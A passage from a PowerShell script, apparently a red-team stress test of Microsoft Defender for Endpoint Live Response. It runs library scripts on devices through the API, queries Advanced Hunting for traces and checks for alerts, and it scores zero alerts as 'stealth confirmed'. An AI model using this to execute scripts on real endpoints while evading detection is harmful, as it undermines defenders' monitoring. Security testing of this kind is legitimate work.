        Write-Host "  Found non-st3 script: $firstOther - testing execution" -ForegroundColor Yellow
        $r = Test-APIValidation -CommandObj @{
            Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value=$firstOther }) })
            Comment="L2_other"
        }
        Log-Result "L2_OTHER_SCRIPT" $r.Status ("Script=" + $firstOther + $SEP + $r.Output)
    } else {
        Log-Result "L2_OTHER_SCRIPT" "SKIP" "No non-st3 scripts in library"
    }
} else { Log-Result "L2_OTHER_SCRIPT" "SKIP" "Library empty or inaccessible" }
Start-Sleep 5

# L3: Advanced Hunting - check for LR activity traces
Write-Host "[L3] Advanced Hunting - LR activity audit" -ForegroundColor Yellow
$huntQuery = @'
let timeWindow = 1h;
union DeviceProcessEvents, DeviceFileEvents, DeviceRegistryEvents, DeviceNetworkEvents
| where Timestamp > ago(timeWindow)
| where InitiatingProcessFileName =~ "powershell.exe" and InitiatingProcessParentFileName =~ "SenseIR.exe"
| summarize EventCount=count(), EventTypes=make_set(ActionType) by DeviceName, FileName, bin(Timestamp, 5m)
| order by Timestamp desc
| take 50
'@
try {
    $huntBody = @{ Query = $huntQuery } | ConvertTo-Json
    $huntResult = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $resultCount = ($huntResult.Results | Measure-Object).Count
    Write-Host "  Hunting results: $resultCount rows" -ForegroundColor Cyan
    $huntOutput = ""
    foreach ($row in ($huntResult.Results | Select-Object -First 20)) {
        $huntOutput += "  " + $row.DeviceName + $SEP + $row.FileName + $SEP + "Events=" + $row.EventCount + $SEP + "Types=" + ($row.EventTypes -join ',') + "`n"
    }
    Log-Result "L3_HUNT_AUDIT" "SUCCESS" "Rows=$resultCount`n$huntOutput"
} catch { Log-Result "L3_HUNT_AUDIT" "FAILED" "$_" }
Start-Sleep 5

# L4: Check for alerts generated by this session
Write-Host "[L4] Alert check for iter10" -ForegroundColor Yellow
$alertQuery = @'
AlertInfo
| where Timestamp > ago(1h)
| join AlertEvidence on AlertId
| project Timestamp, AlertId, Title, Severity, Category, DeviceName
| order by Timestamp desc
| take 20
'@
try {
    $alertBody = @{ Query = $alertQuery } | ConvertTo-Json
    $alertResult = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $alertBody
    $alertCount = ($alertResult.Results | Measure-Object).Count
    if ($alertCount -gt 0) {
        $alertOut = ""
        foreach ($a in $alertResult.Results) { $alertOut += "  ALERT: " + $a.Title + $SEP + $a.Severity + $SEP + $a.DeviceName + "`n" }
        Log-Result "L4_ALERT_CHECK" "ALERTS_FOUND" "$alertCount alerts`n$alertOut"
    } else {
        Log-Result "L4_ALERT_CHECK" "ZERO_ALERTS" "No alerts generated (stealth confirmed)"
    }
} catch { Log-Result "L4_ALERT_CHECK" "QUERY_ERROR" "$_" }

$global:PhaseResults["Phase6_Library"] = ($global:AllResults.Keys | Where-Object { $_ -match "^L\d" }).Count

# ========================================================================
#  FINAL SUMMARY
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Green
Write-Host "  ITER10 MEGA STRESS TEST - FINAL RESULTS" -ForegroundColor Green
Write-Host "  Completed: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

$totalTests = $global:AllResults.Count
$passed = ($global:AllResults.Values | Where-Object { $_.Status -match "SUCCESS|ACCEPTED|PASS|ZERO_ALERTS" }).Count
$failed = ($global:AllResults.Values | Where-Object { $_.Status -match "REJECTED|BLOCKED|FAIL" }).Count
$other = $totalTests - $passed - $failed

Write-Host "`n  Total Tests: $totalTests | Passed: $passed | Failed/Rejected: $failed | Other: $other" -ForegroundColor Cyan

foreach ($phase in $global:PhaseResults.GetEnumerator()) {
    Write-Host "  $($phase.Key): $($phase.Value) tests" -ForegroundColor White
}

Write-Host "`n--- DETAILED RESULTS ---" -ForegroundColor Yellow
foreach ($kv in $global:AllResults.GetEnumerator()) {
    $color = if ($kv.Value.Status -match "SUCCESS|ACCEPTED|ZERO") { "Green" }
             elseif ($kv.Value.Status -match "REJECTED|BLOCKED|FAIL") { "Red" }
             else { "Yellow" }
    Write-Host "`n  [$($kv.Key)] $($kv.Value.Status)" -ForegroundColor $color
    if ($kv.Value.Output) {
        $lines = "$($kv.Value.Output)" -split "`n" | Select-Object -First 30
        foreach ($l in $lines) { if ($l.Trim()) { Write-Host "    $($l.Trim())" -ForegroundColor Gray } }
    }
}

# Save full results to file
$outputFile = Join-Path $PSScriptRoot "iter10_results.txt"
$global:AllResults | ConvertTo-Json -Depth 5 | Out-File $outputFile -Encoding UTF8
Write-Host "`n[SAVED] Full results: $outputFile" -ForegroundColor Green

Write-Host "`n================================================================" -ForegroundColor Green
Write-Host "  ITER10 COMPLETE" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green
